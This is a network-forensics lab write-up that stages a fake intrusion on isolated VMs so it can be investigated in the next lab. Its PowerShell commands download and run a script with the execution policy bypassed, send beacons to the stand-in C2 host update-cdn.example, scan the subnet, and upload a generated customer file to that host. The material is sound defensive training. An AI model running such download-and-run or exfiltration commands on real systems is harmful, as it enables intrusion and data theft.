# LAB 24 — Staging the Incident

`Module 06 — DFIR Network Investigation` · `Kali (sensor + fake attacker) · Windows 10 VM (victim) · tcpdump · Suricata 8.0.8` · `Date: 2026-12-03` · `Status: Complete`

Module 06 investigates one incident from start to finish. Instead of analysing a capture someone else made (as in LAB 15), this lab **produces** the incident on the lab VMs while a sensor records it. LAB 25 then investigates it starting only from the sensor's output, and LAB 26 writes the report.

The scenario: *a company workstation shows unusual activity; contact with unknown external infrastructure and data leaving the network are suspected.*

---

## Repository contents

| Path | Content |
|---|---|
| `README.md` | This write-up |
| `site/c2.py` | Lab-only fake attacker server: serves a harmless script, answers check-ins, receives an upload and prints only its size and SHA-256 (nothing is stored) |
| `screenshots/` | Attacker-side log and victim-side PowerShell output |

The capture (`lab24-incident.pcap`) and the Suricata output are the **input of LAB 25** and are published there, with their hashes.

Everything ran between two VMs on the isolated host-only network. The "malware" is a few PowerShell commands, the delivered script only prints one line, and the "stolen" spreadsheet is generated fake data with `.example` e-mail addresses.

---

## 1. Roles

| Role | Machine | What runs |
|---|---|---|
| Victim workstation | Windows 10 VM `DESKTOP-2F965T3` (user profile `NEXCHAIN-WS01`), `192.168.56.101` | PowerShell 5.1 as the fake implant; Nmap 7.993 |
| "External" attacker infrastructure | Kali `192.168.56.102`, TCP **8080** | `site/c2.py` |
| Network sensor | Kali `eth1` | `tcpdump` (full packets) and Suricata (live, only the three LAB 22 rules) |

Both sensors used the same filter, `host 192.168.56.101 and not host 192.168.56.1`: only traffic involving the victim, and nothing from the physical host PC.

Kali plays two roles here (attacker server and sensor). In a real network those would be different machines; here it simply means the sensor sees every packet the victim exchanges with the attacker, plus broadcasts.

---

## 2. Setup

```console
# Kali, terminal 1: the fake attacker server
mkdir -p ~/lab24 && cd ~/lab24
wget -q https://raw.githubusercontent.com/phvaz/network-defense-traffic-investigation-lab/main/module06-dfir-investigation/lab24-staging-the-incident/site/c2.py
python3 c2.py

# Kali, terminal 2: full packet capture
sudo tcpdump -i eth1 -w ~/lab24/lab24-incident.pcap host 192.168.56.101 and not host 192.168.56.1

# Kali, terminal 3: live IDS with the LAB 22 rules only
mkdir -p ~/lab24/suricata
sudo suricata -c /etc/suricata/suricata.yaml -i eth1 -k none -S ~/lab22/minhas.rules -l ~/lab24/suricata host 192.168.56.101 and not host 192.168.56.1
```

Before recording, `Test-NetConnection 192.168.56.102 -Port 8080` on Windows returned `TcpTestSucceeded : True`.

**Giving the attacker a name.** Real implants usually contact a domain, not a bare IP. A line was added to the victim's `hosts` file (admin PowerShell):

```powershell
Add-Content -Path C:\Windows\System32\drivers\etc\hosts -Value "192.168.56.102 update-cdn.example"
```

`.example` is reserved (RFC 2606) and never resolves on the internet. Because the name is resolved locally, **no DNS query appears on the wire**: the domain is visible to the network sensor only inside the HTTP `Host` header. This is a deliberate limit of the scenario and is revisited in LAB 25.

---

## 3. The incident, in four acts

All times are UTC. Host times come from `(Get-Date).ToUniversalTime()` on the victim; server times from `c2.py` on Kali.

### Act 1 — Delivery

```powershell
Invoke-WebRequest -Uri http://update-cdn.example:8080/static/update.ps1 -OutFile $env:TEMP\update.ps1 -UseBasicParsing
powershell -ExecutionPolicy Bypass -File $env:TEMP\update.ps1
```

A script is downloaded to `%TEMP%` and run with the execution policy bypassed, two common patterns of real first-stage loaders. Output: `lab24 implant started (nothing else happens)`.

### Act 2 — Beaconing

```powershell
1..12 | ForEach-Object { Invoke-WebRequest -Uri "http://update-cdn.example:8080/api/v1/ping?id=$env:COMPUTERNAME" -UseBasicParsing | Out-Null; Start-Sleep -Seconds (10 + (Get-Random -Maximum 5)) }
```

Twelve check-ins carrying the workstation name in the URL, each followed by a 10 s sleep plus 0–4 s of random **jitter**, the way implants avoid a perfectly regular rhythm.

### Act 3 — Internal reconnaissance

```powershell
nmap -sS --top-ports 100 --exclude 192.168.56.1 192.168.56.0/24
```

The victim scans its own subnet for other targets (the physical host excluded).

### Act 4 — Exfiltration

```powershell
1..3000 | ForEach-Object { "$_,cliente$_,cliente$_@acme.example,$(Get-Random -Minimum 1000 -Maximum 99999)" } | Set-Content $env:USERPROFILE\Documents\clientes-export.csv
Get-FileHash $env:USERPROFILE\Documents\clientes-export.csv
Invoke-WebRequest -Uri http://update-cdn.example:8080/api/v1/sync -Method Post -InFile $env:USERPROFILE\Documents\clientes-export.csv -UseBasicParsing | Out-Null
```

A fake customer list is created, hashed **before** it leaves, and uploaded. It was kept small (~140 KB) on purpose: LAB 14's 5 MiB upload lost segments at the capture point and could not be rebuilt from the PCAP; this one should be.

---

## 4. What each side recorded

![Attacker server log: one download, twelve beacons 10 to 14 s apart, one upload with its SHA-256](screenshots/01-attacker-server-download-beacons-upload.png)

![Victim PowerShell: Nmap scan of the subnet, then the customer file hashed and uploaded](screenshots/02-victim-scan-and-upload-hash.png)

| Act | Victim (host clock) | Attacker server (Kali clock) | Ground truth |
|---|---|---|---|
| 1. Delivery | finished 17:45:19 | `download` 17:45:17 | `update.ps1`, 114 bytes, SHA-256 `e710f30716eff861a579d4ee61ea1fdedbe6daecefb1a8485989dfb22253b695` |
| 2. Beaconing | 17:52:47 → 17:55:05 | 12 × `beacon`, 17:52:46 → 17:54:52 | gaps 11, 12, 14, 11, 10, 12, 10, 13, 12, 11, 10 s |
| 3. Recon | 17:55:51 → 17:55:58 | (not logged; not HTTP) | 255 addresses, 3 hosts up, 6.63 s |
| 4. Exfiltration | 18:03:42 → 18:03:44 | `upload` 18:03:44, 143,393 bytes | SHA-256 `24164f9291798f00762d1f3fdaf1e356e871149a6d59582af74a5c5f03a9647d` on **both** sides |

**Reading the numbers.**

- **Beacon duration, 138 s** (17:52:47 → 17:55:05) = 12 fixed sleeps of 10 s (**120 s**) + **18 s** of jitter and request time (≈ 1.5 s per round).
- **Beacon gaps** on the server never repeat exactly, but all fall between 10 and 14 s: periodic, not constant. That is what a beacon detector has to tolerate.
- **Delivery, 2 s** between the server sending the script (17:45:17) and the host finishing (17:45:19): download plus starting a second PowerShell process.
- **Exfiltration hash match**: the file the victim hashed is byte-identical to what the attacker received.

**Scan results, as the victim saw them.**

| Host | Result |
|---|---|
| `192.168.56.100` | Up, 100 closed: VirtualBox's host-only DHCP server |
| `192.168.56.102` | Up, only **8080/tcp open**: the attacker server. Nmap named it **`intranet.acme.lab`**, not `update-cdn.example` |
| `192.168.56.101` | The victim itself: 135, 139, 445 open (Windows RPC/SMB) |

The unexpected name `intranet.acme.lab` for `.102` is a clue left for LAB 25: the same IP has more than one name on the victim.

**Capture.** `tcpdump`: **989 packets captured, 989 received by filter, 0 dropped**. Suricata, stopped afterwards: `eth1: packets: 989, drops: 0`. Two independent tools agree on the packet count. File: `lab24-incident.pcap`, 221,492 bytes, SHA-256 `d789b88879e77d8ba34b174c8b24694fc94929771a1e9f5d6b8e5c8099af03cb`, hashed after `tcpdump` exited.

> **Correction (from LAB 25).** An earlier version of this write-up named the victim `NEXCHAIN-WS01`. That is the Windows user profile visible in the PowerShell prompt. The computer name, `DESKTOP-2F965T3`, was found in the beacon URLs during the LAB 25 investigation.

---

## 5. Limitations of the staged scenario

- **No DNS on the wire.** The domain was resolved from the `hosts` file, so the network evidence shows the name only in HTTP headers.
- **Clocks are not formally synchronised.** Host and server timestamps differ by up to about 1 s (the beacon "started" at 17:52:47 on the host but was logged at 17:52:46 by the server). Both are truncated to whole seconds, so this is within rounding, but the timeline in LAB 26 will use the PCAP's timestamps as the single reference clock.
- **The sensor sees only what reaches Kali.** With VirtualBox's default promiscuous-mode setting (Deny), the host-only network does not copy other VMs' unicast traffic to Kali, so scan probes to other addresses are visible only as ARP broadcasts, not as TCP packets.
- **Ground truth is known.** The incident was staged by the author; the LAB 25–26 investigation was carried out with AI assistance, starting only from the sensor output. LAB 25 deliberately starts from the alerts and must reach each conclusion from evidence, recorded with calibrated language, as if this table did not exist.

---

## 6. Takeaways

- Staging an incident yourself gives a **ground truth** to grade the investigation against: every claim in LAB 25 can be checked against this table.
- Hash files at the source **before** they move (`Get-FileHash` before the upload) and at the destination; the match is what turns "a file was sent" into "this file was sent".
- Keep evidence files small enough for the capture point to keep up; LAB 14 showed what happens otherwise.

---

## 7. Verification Q&A

1. **Why stage the incident instead of analysing someone else's capture?**
   It gives a ground truth: every conclusion in LAB 25 can be graded against what really happened, including the ones the network evidence cannot reach.
2. **Why hash the customer file before it left the victim?**
   A hash at the source, on the wire (LAB 25) and at the destination turns "a file was sent" into "this file was sent". The three must match.
3. **Why do the victim and server times differ by about 1 s?**
   The clocks were not formally synchronised and both logs truncate to whole seconds. The investigation therefore uses one reference clock, the capture's.

---

## 8. References

NIST SP 800-61 (incident handling) · RFC 3227 (evidence collection) · ISO/IEC 27037 (identification, collection and preservation of digital evidence) · MITRE ATT&CK.

---

**Next:** LAB 25 — investigate this incident starting from the Suricata alerts: alert → flow → packets → rebuilt file.
